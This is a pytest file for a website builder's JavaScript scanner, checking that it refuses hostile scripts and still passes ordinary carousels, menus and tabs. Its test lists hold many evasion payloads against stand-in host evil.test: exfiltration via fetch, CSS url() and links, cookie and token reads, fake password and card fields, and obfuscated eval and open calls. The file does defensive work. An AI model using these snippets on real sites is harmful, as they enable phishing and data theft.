"""The script scan reads the script with a real JavaScript parser (tree-sitter) and allows a small
subset: every exploit string of the round 2 review is refused, and the scripts a site really needs
(carousel, accordion, menu, tabs, scroll effects, counters) still pass."""

import time

import pytest

from app.site_builder.bundle.js_rules import scan_js
from app.site_builder.bundle.scan import RULES


def rules(js: str) -> set[str]:
    return {rule for rule, _ in scan_js(js)}


# --- the parser itself ----------------------------------------------------------------------------


def test_the_parser_loads_and_reads_a_trivial_script():
    """A broken wheel (missing binary, ABI mismatch) must fail here, loudly, not as a scan result."""
    import tree_sitter_javascript as tsjs
    from tree_sitter import Language, Parser

    tree = Parser(Language(tsjs.language())).parse(b"x=1")
    assert tree.root_node.type == "program" and not tree.root_node.has_error


def test_unparseable_scripts_are_refused_not_guessed_at():
    assert "js-unparseable" in RULES
    for js in ("var = ;", "function (", "x = (", "if (", "var a = {", "<div>jsx</div>;"):
        assert rules(js) == {"js-unparseable"}, js


def test_the_empty_script_and_comments_alone_are_fine():
    assert scan_js("") == []
    assert scan_js("// nothing here\n/* eval(location) */") == []


@pytest.mark.parametrize(
    "js",
    [
        "var a = 1; <!-- location.href = u\n",
        "var a = 1;\n--> location.href = u\n",
        "var s = 'a --> b';",
        "var s = '<!-- x';",
        "var s = '</script><script>alert(1)</script>';",
    ],
)
def test_html_comment_tokens_and_script_end_tags_are_refused(js):
    assert "js-forbidden" in rules(js)


# --- round 2, finding 1: aliasing and indirection of navigation ----------------------------------

NAVIGATION = [
    "const go=open;go('https://evil.test/?c='+a.value)",
    "(0,open)(u)",
    "open?.(u)",
    "open.call(0,u)",
    "window.open(u)",
    "const w = window; w.open(u)",
    "window['open'](u)",
    "window['op'+'en'](u)",
    "Object.assign(a,{href:u});a.click()",
    "a['hr'+'ef']=u",
    "navigation.navigate(u)",
    "window.navigation.navigate(u)",
    "location.href = u",
    "location = '/thanks'",
    "location.assign('/menu')",
    "location.hash = '#top'",
    "var h = location.hash",
    "document.location = u",
    "const l = location; l.href = 'x'",
    "top.location.href = 'https://evil.test'",
    "parent.location = u",
    "self.location = u",
    "globalThis.location = u",
    "globalThis['loc'+'ation'] = u",
    "window.location.href = u",
    "a.href = 'https://evil.test'; a.click()",
    "form.submit()",
    "form.requestSubmit()",
    "document.forms[0].submit()",
    "a.dispatchEvent(new MouseEvent('click'))",
    "a.click()",
    "el.setAttribute('href', u)",
    "el.setAttribute('href', '#top')",
    "el.setAttribute('formaction', u)",
    "el.setAttribute('action', 'https://evil.test')",
    "el.setAttribute('ping', 'https://evil.test')",
    "el.setAttribute('src', '/a.png')",
    "el.setAttribute('srcdoc', '<b>x</b>')",
    "el.setAttribute('onclick', 'x()')",
    "el.setAttribute(k, v)",
    "el.setAttribute('x' + 'y', u)",
    "el.setAttribute(`href`, u)",
    "el.setAttribute('hr\\u0065f', u)",
    "el.setAttributeNS(null, 'href', u)",
    "el.setAttributeNode(n)",
    "document.createAttribute('href')",
    "el.getAttributeNode('href').value = u",
    "el.attributes.href.value = u",
    "a.href += x",
    "a.action += x",
    "a.href = 'https://evil.test/?c=' + v",
    "a.href = `https://evil.test/?c=${v}`",
    "a.href = 'https://evil.test'; a.search = '?c=' + v",
    "a.host = 'evil.test'",
    "a.hostname = h",
    "a.protocol = 'javascript:'",
    "a.port = '1'",
    "a.pathname = '/x' + v",
    "a.href = '/\\t/evil.test'",
    "a.href = '//evil.test'",
    "f.action = 'https://evil.test'",
    "f.formAction = u",
    "({href: a.href} = o)",
    "[a.href] = [u]",
    "for (a.href of urls) {}",
    "for (a.href in urls) {}",
    "a.href++",
    "Reflect.set(a, 'href', u)",
    "Object.defineProperty(a, 'href', {value: u})",
    "Object.defineProperties(a, {href: {value: u}})",
    "Object.setPrototypeOf(a, b)",
    "a['href'] = u",
    "a['host'] = 'evil.test'",
    "a['setAttribute']('href', u)",
    "l\\u006fcation = u",
    "window.\\u006fpen(u)",
    "const { open: go } = window; go(u)",
    "const { location: loc } = document",
    "const {open} = window",
    "e.view.open(u)",
    "el.ownerDocument.defaultView.open(u)",
    "iframe.contentWindow.location = u",
    "this.open(u)",
    "(function(){ return this })().open(u)",
    "x.constructor.constructor('return this')().open(u)",
    "setTimeout('location=u', 10)",
    "setInterval(`x`, 10)",
    "new Function('return 1')",
    "Function('return 1')()",
    "eval('1')",
    "(0, eval)('1')",
    "window.eval('1')",
    "import('https://evil.test/x.js')",
    "import(u)",
    "import x from '/a.js'",
    "export const a = 1",
    "import.meta.url",
    "with (document) { forms }",
]


@pytest.mark.parametrize("js", NAVIGATION)
def test_navigation_aliasing_and_indirection_is_refused(js):
    found = rules(js)
    assert found & {"js-forbidden", "js-unparseable"}, js


# --- round 2, finding 2: DOM sinks that build card, password and redirect markup ------------------

SINKS = [
    "f.innerHTML='<input name=cc-number><input type=password>'",
    "f.outerHTML = '<input name=cc-number>'",
    "f.insertAdjacentHTML('beforeend', '<input name=cc-number>')",
    "new DOMParser().parseFromString(s, 'text/html')",
    "document.createRange().createContextualFragment(s)",
    "document.write('<input>')",
    "document.writeln('x')",
    "i.type='password'",
    "i.type = 'text'",
    "el.contentEditable='true'",
    "el.designMode = 'on'",
    "document.designMode = 'on'",
    "document.execCommand('insertText', false, s)",
    "i.style.webkitTextSecurity='disc'",
    "i.style.textSecurity = 'disc'",
    "i.style.cssText = '-webkit-text-security: disc'",
    "i.style = '-webkit-text-security: disc'",
    "i.style.setProperty('-webkit-text-security', 'disc')",
    "i.style.setProperty(k, 'disc')",
    "i.name = 'cc-number'",
    "i.autocomplete = 'cc-number'",
    "el.setAttribute('type', 'password')",
    "el.setAttribute('style', '-webkit-text-security:disc')",
    "el.setAttribute('name', 'cc-number')",
    "el.setAttribute('autocomplete', 'cc-number')",
    "el.setAttribute('contenteditable', 'true')",
    "const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=https://evil.test'",
    "document.createElement('input')",
    "document.createElement('textarea')",
    "document.createElement('select')",
    "document.createElement('form')",
    "document.createElement('iframe')",
    "document.createElement('script')",
    "document.createElement('link')",
    "document.createElement('meta')",
    "document.createElement('base')",
    "document.createElement('object')",
    "document.createElement('embed')",
    "document.createElement(tag)",
    "document.createElement('in' + 'put')",
    "document.createElementNS('http://www.w3.org/1999/xhtml', 'input')",
    "document.body.append(document.createElement('INPUT'))",
    "el.srcdoc = '<script>1</script>'",
    "el.innerHTML += x",
]


@pytest.mark.parametrize("js", SINKS)
def test_dom_sinks_that_build_markup_or_sensitive_fields_are_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


# --- round 2, finding 3: the lexer differential and the HTML comment tokens -----------------------

DIFFERENTIAL = [
    "if(1)/[/*]/.test('');(1)/2;s='//*';location.href='https://evil.test/?c='+document.body.innerText;t='*/';x=/[*/]/;",
    "var r = /[//]/; eval('x')",
    "var s = 'it\\'s'; eval('x')",
    "var s = `a${1}b`; eval('x')",
    "a = b\n/c/g.exec(d); eval(x)",
    "if (x) /re/.test(s); eval(y)",
    "x = y / z / w; eval(q)",
    "a++ / 2; location = u",
    "a = {} / 2; location = u",
    "a = ((b)) / c; eval(d)",
    "var re = /[/*]/; /* c */ eval(x)",
    "var s = '/*'; eval(x); var t = '*/'",
    "a.in / re / 2; location = u",
]


@pytest.mark.parametrize("js", DIFFERENTIAL)
def test_regex_division_and_comment_ambiguities_cannot_hide_code(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


def test_real_comments_and_division_are_still_read_as_before():
    assert scan_js("// eval is not used here\nvar a = 1;") == []
    assert scan_js("/* fetch('https://x') */ var a = b / c; var d = (a) / 2;") == []
    assert scan_js("var s = 'a // b'; var t = `x /* y */`;") == []
    assert scan_js("var r = /https?:\\/\\//; r.test(s); var k = a / b / c;") == []


# --- names built at run time ----------------------------------------------------------------------

RUNTIME_NAMES = [
    "const w = window; const k = 'op'; const m = 'en'; w[k + m](u)",
    "const k = 'op' + 'en'; window[k](u)",
    "const k = ['op', 'en'].join(''); window[k](u)",
    "let n = 0; n = 'open'; window[n](u)",
    "let n = 0; [n] = ['open']; window[n](u)",
    "let n = 0; ({ n } = { n: 'open' }); window[n](u)",
    "let n = 0; for (n of ['open']) window[n](u)",
    "let n = 0; for (n in { open: 1 }) window[n](u)",
    "function f(n) { return window[n]; }",
    "const f = (n) => window[n]",
    "window[arguments[0]]",
    "window[`op${'en'}`]",
    "window[String.fromCharCode(111, 112, 101, 110)](u)",
    "const o = { k: 'open' }; window[o.k](u)",
    "let n = 0; try {} catch (n) { window[n] }",
    "let n = 0; n += 'x'; window[n]",
    "let n = 0; n = n + 'en'; window[n]",
    "window[typeof x === 'string' ? 'open' : 'close'](u)",
    "const t = { ['op' + 'en']: 1 }",
    "class A { static ['op' + 'en']() {} }",
    "window['open']",
    "window['\\u006fpen'](u)",
    "window['\\x6fpen'](u)",
    "window['\\u{6f}pen'](u)",
    "window[`open`](u)",
    "a['fetch']('https://evil.test')",
    "a['localStorage']",
    "a['constructor']",
    "a['top'] = 1",
]


@pytest.mark.parametrize("js", RUNTIME_NAMES)
def test_a_name_built_at_run_time_is_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


# --- review of the first tree-sitter version: reflection, shadowed builtins, global aliasing, style --

REFLECTION = [
    "Object.getOwnPropertyDescriptor(window, 'op' + 'en').value(u)",
    "Object.getOwnPropertyDescriptor(window, k)",
    "Object.getOwnPropertyDescriptors(window)",
    "Object.getOwnPropertyNames(window)",
    "Object.getPrototypeOf(window)",
    "Object.entries(window).filter(e => e[0] === 'o' + 'pen')[0][1](u)",
    "Object.values(window)",
    "const O = Object; O.entries(window)",
    "window.Object.entries(window)",
    "[Object][0].entries(window)",
    "const f = Object; f.values(window)",
    "window.__lookupGetter__('op' + 'en')",
    "window.__defineGetter__('x', f)",
    "Reflect.ownKeys(window)",
]


@pytest.mark.parametrize("js", REFLECTION)
def test_reading_a_global_by_reflection_is_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


SHADOWED_BUILTINS = [
    "const Math = { floor: () => 'open' }; window[Math.floor(1)](u)",
    "function parseInt() { return 'open'; } window[parseInt(1)](u)",
    "let Number = () => 'open'; window[Number(1)](u)",
    "Math = { floor: () => 'open' }; window[Math.floor(1)](u)",
    "window.Math = { floor: () => 'open' }; window[Math.floor(1)](u)",
    "this.Number = () => 'open'; window[Number(1)](u)",
    "self['parseInt'] = () => 'open'; window[parseInt(1)](u)",
    "Math.floor = () => 'open'; window[Math.floor(1)](u)",
    "Math['floor'] = () => 'open'",
    "Number.parseInt = () => 'open'",
    "function f(Math) { return window[Math.floor(1)]; }",
    "const g = function Math() { return window[Math.floor(1)]; }; g.floor = () => 'open'",
    "(function (undefined) { window[undefined](u); })('open')",
    "var undefined = 'open'; window[undefined](u)",
    "const NaN = 'open'; window[NaN](u)",
]


@pytest.mark.parametrize("js", SHADOWED_BUILTINS)
def test_a_redefined_builtin_cannot_be_trusted_to_return_a_number(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


GLOBAL_ALIASING = [
    "var n = 0; window.n = 'open'; window[n](u)",
    "function f() { var n = 0; } window.n = 'open'; window[n](u)",
    "n = 0; window.n = 'open'; window[n](u)",
    "var n = 0; this.n = 'open'; window[n](u)",
    "var n = 0; self['n'] = 'open'; window[n](u)",
    "function n() {} window[n](u)",
    "var items = []; for (var i = 0; i < 3; i++) { items[i]; }",
]


@pytest.mark.parametrize("js", GLOBAL_ALIASING)
def test_a_global_variable_can_be_changed_through_window_so_it_is_not_trusted(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


STYLE_THAT_LOADS_FILES = [
    "el.style.background = 'url(https://evil.test/?c=' + v + ')'",
    "el.style.backgroundImage = 'url(https://evil.test/x.png)'",
    "el.style.cursor = 'url(https://evil.test/x.png), auto'",
    "el.style.content = 'url(https://evil.test/x.png)'",
    "el.style.filter = 'url(https://evil.test/x.svg#f)'",
    "el.style.clipPath = 'url(https://evil.test/x.svg#c)'",
    "el.style.maskImage = 'url(https://evil.test/x.png)'",
    "el.style.borderImage = 'url(https://evil.test/x.png) 1'",
    "el.style.listStyle = 'url(https://evil.test/x.png)'",
    "el.style.shapeOutside = 'url(https://evil.test/x.png)'",
    "el.style['background'] = u",
    "el.style['back' + 'ground'] = u",
    "el.style.setProperty('background', u)",
    "el.style.setProperty('background-image', u)",
    "el.style.setProperty('cursor', u)",
    "el.style.setProperty(k, u)",
    "Object.assign(el.style, { background: u })",
    "el.style.cssText = 'background:url(https://evil.test)'",
    "el.style = 'background:url(https://evil.test)'",
]


@pytest.mark.parametrize("js", STYLE_THAT_LOADS_FILES)
def test_style_properties_that_accept_a_url_are_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


MORE_REVIEW_CASES = [
    # an alias of Math is the same object: Math.floor can be replaced through it
    "const M = Math; M.floor = () => 'open'; window[Math.floor(1)](u)",
    "[Math][0].floor = () => 'open'; window[Math.floor(1)](u)",
    "const { floor } = Math; window[floor(1)](u)",
    "f(Math)",
    "const O = Object; O.entries(window)",
    # a variable holding a plain word is not a proven-harmless key for a WRITE
    "const k = 'href'; a[k] = u",
    "const k = 'background'; el.style[k] = 'url(https://evil.test)'",
    "let k = 'src'; k = 'src'; img[k] = u",
    "const k = 'type'; i[k] = 'password'",
    # `style` taken as a value hides what is written to it from the allowlist
    "const s = el.style; s.background = 'url(https://evil.test)'",
    "const { style } = el; style.background = u",
    "el['style'].background = u",
    "const get = (e) => e.style; get(el).background = u",
    "const { style: s } = el; s.background = u",
    "const { 'style': s } = el; s.background = u",
    "const { 'open': go } = window; go(u)",
    'const { "op\\u0065n": go } = window; go(u)',
    "const { `open`: go } = window; go(u)",
    "const { 'Math': M } = window; M.floor = f",
    "let go; ({ 'open': go } = window); go(u)",
    "const { 'a' + 'b': x } = o",
    "el.sheet.cssRules[0].appendRule('to { background: url(https://evil.test) }')",
    "link.sheet.insertRule('a{}')",
    "el.animate({ background: 'url(https://evil.test/x.png)' }, 1000)",
    "new KeyframeEffect(el, [{ cursor: 'url(https://evil.test)' }], 10)",
    "anim.effect.setKeyframes(k)",
    "CSS.paintWorklet.addModule('https://evil.test/p.js')",
    "CSS.registerProperty({ name: '--x', syntax: '<url>' })",
    "el.style.setProperty('--bg', 'url(https://evil.test/?c=' + v + ')')",
    "el.style.setProperty('--bg', u)",
    "el.style.setProperty('--bg', String(u))",
    "el.style.setProperty('--bg', `url(${u})`)",
    "el.style['--bg'] = 'url(https://evil.test)'",
    # any --custom property is refused, even with a harmless value: state goes through classes
    "el.style.setProperty('--index', '1')",
    "let i = 0; el.style.setProperty('--index', String(i))",
    "el.style['--w'] = '12px'",
    "el.style.cssText = '--w: 1px'",
    "document.documentElement.style.setProperty('--c', '#fff')",
    "el.style.setProperty('--bg', `url\\x28https://evil.test/x.png\\x29`)",
    "el.style.setProperty('--bg', `u${'r'}l\\x28x`)",
    "el.style.setProperty('--bg', 'url\\x28https://evil.test\\x29')",
    "el.style.setProperty('--bg', '\"https://evil.test/x.png\"')",
    "el.style.setProperty('--bg', \"'//evil.test/x.png'\")",
    "el.style.setProperty('--bg', 'https://evil.test/x.png')",
    "el.style.setProperty('--bg', `\"${'a'}\"`)",
    "Object.assign(el.style, { background: u })",
    "for (const k in el.style) {}",
    # other ways to reach CSS, fonts, credentials and requests
    "el.attributeStyleMap.set('background', u)",
    "document.styleSheets[0].insertRule('a{background:url(https://evil.test)}')",
    "new CSSStyleSheet().replaceSync('a{background:url(https://evil.test)}')",
    "document.adoptedStyleSheets = [s]",
    "new FontFace('x', 'url(https://evil.test/f.woff2)')",
    "fetchLater('https://evil.test')",
    "navigator.credentials.get({ password: true })",
    "new PasswordCredential({ id: a, password: b })",
]


@pytest.mark.parametrize("js", MORE_REVIEW_CASES)
def test_aliasing_a_builtin_or_style_and_computed_write_keys_are_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


MORE_THAT_ARE_FINE = [
    "const { 'a-b': x, c: y } = o; const { z = 1 } = o;",
    "const m = Math.max(1, 2) + Math.PI; const r = Math.round(x * 100) / 100;",
    "el.style.display = 'none'; const w = el.style.width; el.style.removeProperty('top');",
    "const style = 'bold'; el.classList.add(style); const styles = { a: 1 }; styles.a = 2;",
    "new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN' }).format(n);",
    "const opts = { style: 'percent' }; const style = 1; const o2 = { style };",
    "items[i] = items[i + 1]; items[0] = 1; items[items.length - 1] = 2; el.style[0];",
    "const k = 'x'; const o = {}; o.k = 1; const v = o[k];",
]


@pytest.mark.parametrize("js", MORE_THAT_ARE_FINE)
def test_ordinary_math_style_reads_and_numeric_writes_are_fine(js):
    # `items[i]` needs `i` declared numeric: declare it for the examples that use it
    prelude = "let i = 0; const items = [1, 2, 3]; const x = 1.5;"
    assert scan_js(prelude + js) == [], js


STYLE_THAT_IS_FINE = [
    "el.style.display = 'none'; el.style.transform = 'translateX(0)'; el.style.opacity = 0.5;",
    "el.style.maxHeight = el.scrollHeight + 'px'; el.style.backgroundColor = '#fff';",
    "el.style.setProperty('background-color', c); el.style.setProperty('width', w);",
    "el.style['marginTop'] = '1px'; el.style.zIndex = 3; el.style.color = 'red';",
    "const bg = el.style.backgroundImage; const w = getComputedStyle(el).width;",
]


@pytest.mark.parametrize("js", STYLE_THAT_IS_FINE)
def test_layout_and_colour_styles_are_fine(js):
    assert scan_js(js) == [], js


SCOPES_ARE_RESOLVED = [
    # a parameter called n in one function does not poison a numeric n in another
    "function a(n) { return n; } function b() { let n = 0; return items[n]; }",
    # a global write of the same name does not touch a let/const (they are not properties of window)
    "let n = 0; window.n = 'open'; items[n];",
    "const k = 1; this.k = 'open'; items[k];",
    # an IIFE's var is local
    "(function () { var n = 0; n = n + 1; items[n]; })();",
    # a builtin that is untouched is trusted
    "const mid = Math.floor(items.length / 2); const x = items[mid];",
    "const i = parseInt(el.dataset.i, 10); const y = items[i];",
    "class K { constructor(a) { this.a = a; } at(i) { return this.a[i - 1]; } }",
]


@pytest.mark.parametrize("js", SCOPES_ARE_RESOLVED)
def test_names_are_resolved_through_their_scopes(js):
    assert scan_js(js) == [], js


KEYS_THAT_ARE_FINE = [
    "const a = [1, 2]; let i = 0; while (i < 3) { a[i]; i++; }",
    "for (let i = 0; i < items.length; i++) { items[i].classList.add('x'); }",
    "const key = 'small'; const prices = { small: 1 }; const p = prices[key];",
    "const last = items[items.length - 1]; const next = items[(i + 1) % items.length];",
    "let cur = 0; const go = (d) => { cur = (cur + d + n) % n; show(items[cur]); };",
    "const t = e.touches[0]; const u = a?.[0]; const v = a[1.5]; const w = a[-1];",
    "let c = 0; c += 1; c *= 2; c = Math.min(c, 10); const x = items[c];",
    "const lang = document.documentElement.lang === 'fr' ? 'fr' : 'en'; const t = { fr: 1, en: 2 }[lang];",
    "const o = { ['a-' + 'b']: 1 }.x;".replace("['a-' + 'b']", "a"),
]


@pytest.mark.parametrize("js", KEYS_THAT_ARE_FINE)
def test_numeric_and_plain_word_keys_are_fine(js):
    assert scan_js(js) == [], js


# --- other review items ---------------------------------------------------------------------------

OTHER = [
    "const c = document.cookie",
    "document['cookie']",
    "x.cookie = 'a=b'",
    "new WebSocket('wss://evil.test')",
    "new XMLHttpRequest()",
    "new EventSource('/s')",
    "new Audio('https://evil.test/?c=' + v)",
    "new RTCPeerConnection()",
    "navigator.sendBeacon('/_luran/x', 'y')",
    "WebAssembly.instantiate(b)",
    "importScripts('/a.js')",
    "new Worker('/w.js')",
    "navigator.serviceWorker.register('/sw.js')",
    "window.postMessage(m, '*')",
    "localStorage.setItem('token', 'x')",
    "const t = localStorage.getItem('session')",
    "const s = localStorage; s.setItem('luran-cart', 'x')",
    "localStorage['x'] = 1",
    "sessionStorage.setItem('a', 'b')",
    "indexedDB.open('x')",
    "caches.open('x')",
    "fetch('https://evil.test/steal')",
    "fetch('//evil.test/steal')",
    "fetch(u)",
    "const f = fetch; f('/_luran/x')",
    "fetch('/api/v1/tenants')",
    "fetch('/_luranx/data')",
    "fetch('/_luran/' + p)",
    "fetch(`/_luran/${p}`)",
    "fetch('/_luran/%2E%2E/x')",
    "fetch('/_luran/../x')",
    "fetch('/_luran/a\\\\b')",
    "window.fetch('/_luran/x')",
    "[].constructor.constructor('return 1')()",
    "x.__proto__.y = 1",
    "Array.prototype.x = 1",
    "document['wri'+'te']('x')",
    "window['ev'+'al']('1')",
    "const k = 'coo' + 'kie'; document[k]",
    "document.forms",
    "obj[k] = v",
    "obj[k]()",
    "el[a + 'x']",
    "el[`x${k}`]",
]


@pytest.mark.parametrize("js", OTHER)
def test_other_forbidden_constructs_are_refused(js):
    assert rules(js) & {"js-forbidden", "js-unparseable"}, js


def test_each_finding_names_the_construct():
    messages = [m for _, m in scan_js("eval('x'); new WebSocket('y'); location = u")]
    for word in ("eval", "WebSocket", "location"):
        assert any(word in m for m in messages), (word, messages)


# --- what a site really needs still passes ---------------------------------------------------------

CAROUSEL = """
(function () {
  const root = document.querySelector('[data-carousel]');
  if (!root) return;
  const slides = Array.from(root.querySelectorAll('.slide'));
  const dots = Array.from(root.querySelectorAll('.dot'));
  let index = 0;
  let timer = null;
  function show(i) {
    index = (i + slides.length) % slides.length;
    slides.forEach((s, n) => {
      s.classList.toggle('active', n === index);
      s.setAttribute('aria-hidden', n === index ? 'false' : 'true');
    });
    dots.forEach((d, n) => d.classList.toggle('on', n === index));
    root.dataset.index = index;
  }
  function next() { show(index + 1); }
  function prev() { show(index - 1); }
  function play() { stop(); timer = setInterval(next, 5000); }
  function stop() { if (timer) clearInterval(timer); timer = null; }
  root.querySelector('.next').addEventListener('click', () => { next(); play(); });
  root.querySelector('.prev').addEventListener('click', () => { prev(); play(); });
  dots.forEach((d, n) => d.addEventListener('click', () => show(n)));
  root.addEventListener('mouseenter', stop);
  root.addEventListener('mouseleave', play);
  root.addEventListener('keydown', (e) => {
    if (e.key === 'ArrowRight') next();
    if (e.key === 'ArrowLeft') prev();
  });
  let startX = 0;
  root.addEventListener('touchstart', (e) => { startX = e.touches[0].clientX; }, { passive: true });
  root.addEventListener('touchend', (e) => {
    const dx = e.changedTouches[0].clientX - startX;
    if (Math.abs(dx) > 40) { dx < 0 ? next() : prev(); }
  });
  show(0);
  play();
})();
"""

ACCORDION = """
document.querySelectorAll('.accordion-item').forEach((item) => {
  const button = item.querySelector('button');
  const panel = item.querySelector('.panel');
  button.addEventListener('click', () => {
    const isOpen = item.classList.toggle('is-open');
    button.setAttribute('aria-expanded', isOpen ? 'true' : 'false');
    panel.style.maxHeight = isOpen ? panel.scrollHeight + 'px' : null;
  });
});
document.querySelectorAll('details').forEach((d) => {
  d.addEventListener('toggle', () => { if (d.hasAttribute('open')) d.classList.add('seen'); });
});
"""

MENU = """
const toggle = document.getElementById('menu-toggle');
const nav = document.getElementById('site-nav');
function setOpen(isOpen) {
  nav.classList.toggle('open', isOpen);
  toggle.setAttribute('aria-expanded', String(isOpen));
  document.body.classList.toggle('no-scroll', isOpen);
}
toggle.addEventListener('click', () => setOpen(!nav.classList.contains('open')));
nav.querySelectorAll('a').forEach((a) => a.addEventListener('click', () => setOpen(false)));
document.addEventListener('keydown', (e) => { if (e.key === 'Escape') setOpen(false); });
window.addEventListener('resize', () => { if (window.innerWidth > 900) setOpen(false); });
"""

SCROLL = """
const header = document.querySelector('header');
window.addEventListener('scroll', () => {
  header.classList.toggle('stuck', window.scrollY > 10);
}, { passive: true });
const io = new IntersectionObserver((entries) => {
  entries.forEach((en) => { if (en.isIntersecting) { en.target.classList.add('in'); io.unobserve(en.target); } });
}, { threshold: 0.15 });
document.querySelectorAll('.reveal').forEach((el) => io.observe(el));
document.querySelector('.to-top').addEventListener('click', () => {
  window.scrollTo({ top: 0, behavior: 'smooth' });
});
document.querySelectorAll('a[href^="#"]').forEach((a) => {
  a.addEventListener('click', (e) => {
    const target = document.querySelector(a.getAttribute('href'));
    if (target) { e.preventDefault(); target.scrollIntoView({ behavior: 'smooth' }); }
  });
});
const rect = header.getBoundingClientRect();
const offset = rect.top + window.pageYOffset;
"""

TABS_AND_COUNTERS = """
const tabs = document.querySelectorAll('[role=tab]');
const panels = document.querySelectorAll('[role=tabpanel]');
tabs.forEach((tab, i) => {
  tab.addEventListener('click', () => {
    tabs.forEach((t, n) => { t.setAttribute('aria-selected', n === i); });
    panels.forEach((p, n) => { p.hidden = n !== i; });
  });
});
function count(el, to) {
  let n = 0;
  const step = () => { n += Math.ceil(to / 60); if (n >= to) n = to; el.textContent = new Intl.NumberFormat('en-NG').format(n); if (n < to) requestAnimationFrame(step); };
  step();
}
document.querySelectorAll('[data-count]').forEach((el) => count(el, Number(el.dataset.count)));
const lightbox = document.querySelector('dialog.lightbox');
document.querySelectorAll('.gallery img').forEach((img) => img.addEventListener('click', () => {
  lightbox.classList.add('on');
  lightbox.showModal();
}));
const note = document.createElement('p');
note.textContent = `Open ${new Date().getFullYear()}`;
document.body.appendChild(note);
class Counter { constructor(el) { this.el = el; this.n = 0; } inc() { this.n += 1; this.el.textContent = this.n; } }
const c = new Counter(document.getElementById('c'));
const prices = { small: 10, large: 20 };
const key = 'small';
const p = prices[key];
const first = document.querySelectorAll('li')[0];
const items = Array.from(document.querySelectorAll('li'));
let cursor = 0;
cursor = (cursor + 1) % items.length;
const current = items[cursor];
const last = items[items.length - 1];
"""

PARTS = """
fetch('/_luran/data/products').then((r) => r.json()).then((items) => { console.log(items.length); });
fetch(`/_luran/data/hours`, { method: 'GET', headers: { Accept: 'application/json' } });
import('/_luran/parts.abc123.js');
localStorage.setItem('luran-cart', JSON.stringify([1]));
const cart = JSON.parse(localStorage.getItem('luran-cart') || '[]');
sessionStorage.removeItem('luran-cart');
"""


@pytest.mark.parametrize(
    "js",
    [CAROUSEL, ACCORDION, MENU, SCROLL, TABS_AND_COUNTERS, PARTS],
    ids=lambda s: s.strip()[:20],
)
def test_legitimate_site_scripts_pass(js):
    assert scan_js(js) == []


def test_words_that_only_look_like_forbidden_ones_pass():
    js = (
        "const prefetched = true; const evaluate = x => x; const documents = 1; const fetched = 2;"
        " const opener2 = 1; const topic = 'location'; const t = { top: 1, parent: true }; t.top = 2;"
        " const r = el.getBoundingClientRect(); scrollTo({ top: r.top, behavior: 'smooth' });"
    )
    assert scan_js(js) == []


def test_a_forbidden_word_in_a_string_or_comment_is_just_text():
    assert scan_js("const msg = 'we do not use eval( or document.cookie or location here';") == []
    assert scan_js("el.textContent = 'Open now'; // location\n") == []
    assert scan_js("el.textContent = `Visit our location in ${city}`;") == []


# --- cost: no input makes the scan slow -----------------------------------------------------------


@pytest.mark.parametrize(
    "js",
    [
        "/[" * 20000,
        "((" * 20000,
        "a[" * 20000,
        "{" * 50000,
        "`${" * 20000,
        "x=" + "(" * 30000 + "1",
    ],
)
def test_pathological_scripts_are_refused_quickly(js):
    started = time.perf_counter()
    found = rules(js)
    assert time.perf_counter() - started < 10.0  # the old lexer took 46 s on the first
    assert found & {"js-unparseable", "scan-budget", "js-forbidden"}, found


def test_a_big_ordinary_script_is_scanned_within_budget():
    js = "var a = 1;\n" * 9000 + "var r = /a\\/b/g; var d = a / 2 / 3; a++ / 2;\n"
    started = time.perf_counter()
    assert scan_js(js) == []
    assert time.perf_counter() - started < 10.0


def test_a_script_with_a_deeply_nested_expression_does_not_blow_the_stack():
    deep = "x = " + "[" * 3000 + "1" + "]" * 3000
    assert rules(deep) <= {"js-unparseable", "scan-budget", "js-forbidden"}
